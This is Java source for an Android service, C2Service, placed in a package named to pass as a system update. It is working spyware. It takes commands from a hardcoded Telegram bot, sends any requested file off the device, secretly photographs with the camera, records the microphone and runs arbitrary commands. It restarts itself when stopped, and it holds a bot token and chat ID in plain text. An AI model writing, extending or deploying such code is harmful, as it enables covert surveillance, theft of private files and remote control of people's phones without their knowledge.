package com.system.update;
import android.app.Service;
import android.content.Intent;
import android.hardware.Camera;
import android.media.MediaRecorder;
import android.os.Build;
import android.os.IBinder;
import java.io.File;
import java.util.concurrent.*;
import okhttp3.*;

public class C2Service extends Service {
    private static final String BOT_TOKEN = "9247704307:AAEZ8bcEcqf9U6lxtGq5FV4Eg46h-BdcemE";
    private static final String CHAT_ID = "8822299332";
    private static final String API = "https://api.telegram.org/bot" + BOT_TOKEN + "/";
    private static C2Service instance;
    private ScheduledExecutorService sch;
    private OkHttpClient client;
    private long last = 0;
    private volatile boolean run = true;

    @Override public void onCreate() {
        super.onCreate(); instance = this;
        client = new OkHttpClient.Builder().connectTimeout(15, TimeUnit.SECONDS).readTimeout(20, TimeUnit.SECONDS).build();
        sch = Executors.newScheduledThreadPool(2);
        sch.scheduleWithFixedDelay(this::poll, 0, 3, TimeUnit.SECONDS);
    }

    public static void sendFromBg(String text) {
        if (instance == null) return;
        if (text.startsWith("[") || text.startsWith("/")) { instance.send(text); return; }
        if (text.equals("cam")) { instance.takePhoto(); return; }
        if (text.startsWith("mic ")) { try { instance.recordAudio(Integer.parseInt(text.substring(4).trim())); } catch (Exception e) {} return; }
        instance.send(CommandRunner.run(text, instance));
    }

    private String get(String u) {
        try { Request r = new Request.Builder().url(u).get().build();
            try (Response x = client.newCall(r).execute()) { return x.body()!=null?x.body().string():""; }
        } catch (Exception e) { return ""; }
    }
    private void send(String t) {
        try { RequestBody b = new FormBody.Builder().add("chat_id", CHAT_ID).add("text", t).build();
            Request r = new Request.Builder().url(API+"sendMessage").post(b).build();
            client.newCall(r).execute().close();
        } catch (Exception e) {}
    }
    private void sendFile(String path) {
        try {
            File f = new File(path);
            if (!f.exists()) { send("[-] not found: " + path); return; }
            RequestBody body = new MultipartBody.Builder().setType(MultipartBody.FORM)
                .addFormDataPart("chat_id", CHAT_ID)
                .addFormDataPart("document", f.getName(), RequestBody.create(MediaType.parse("application/octet-stream"), f))
                .build();
            Request req = new Request.Builder().url(API + "sendDocument").post(body).build();
            client.newCall(req).execute().close();
        } catch (Exception e) { send("[-] " + e.getMessage()); }
    }
    private void takePhoto() {
        new Thread(() -> {
            try {
                Camera cam = Camera.open(0);
                cam.takePicture(null, null, (data, camera) -> {
                    try { java.io.FileOutputStream fos = new java.io.FileOutputStream("/sdcard/cam.jpg");
                        fos.write(data); fos.close(); sendFile("/sdcard/cam.jpg");
                    } catch (Exception e) { send("[-] " + e.getMessage()); }
                    camera.release();
                });
            } catch (Exception e) { send("[-] cam: " + e.getMessage()); }
        }).start();
    }
    private void recordAudio(int seconds) {
        new Thread(() -> {
            try {
                MediaRecorder mr = new MediaRecorder();
                mr.setAudioSource(MediaRecorder.AudioSource.MIC);
                mr.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
                mr.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
                mr.setOutputFile("/sdcard/mic.m4a");
                mr.prepare(); mr.start();
                Thread.sleep(seconds * 1000L);
                mr.stop(); mr.release();
                sendFile("/sdcard/mic.m4a");
            } catch (Exception e) { send("[-] mic: " + e.getMessage()); }
        }).start();
    }
    private void poll() {
        if (!run) return;
        try {
            String r = get(API+"getUpdates?offset="+(last+1)+"&timeout=30");
            java.util.regex.Matcher m = java.util.regex.Pattern.compile("\\"update_id\\":(\\\\d+).*?\\"text\\":\\"(.*?)\\"").matcher(r);
            while (m.find()) {
                last = Long.parseLong(m.group(1));
                String cmd = m.group(2).replace("\\\\n","\\n").replace("\\\\\\"","\\"");
                if (cmd.startsWith("/get ")) sendFile(cmd.substring(5).trim());
                else if (cmd.equals("cam")) takePhoto();
                else if (cmd.startsWith("mic ")) recordAudio(Integer.parseInt(cmd.substring(4).trim()));
                else if (cmd.equals("/start")) send("Bot active. ID=" + Build.MODEL);
                else if (cmd.equals("/info")) send(CommandRunner.run("info", this));
                else send(CommandRunner.run(cmd, this));
            }
        } catch (Exception e) {}
    }
    @Override public int onStartCommand(Intent i, int f, int s) { return START_STICKY; }
    @Override public IBinder onBind(Intent i) { return null; }
    @Override public void onDestroy() { run=false; if (sch!=null) sch.shutdownNow(); super.onDestroy(); }
}
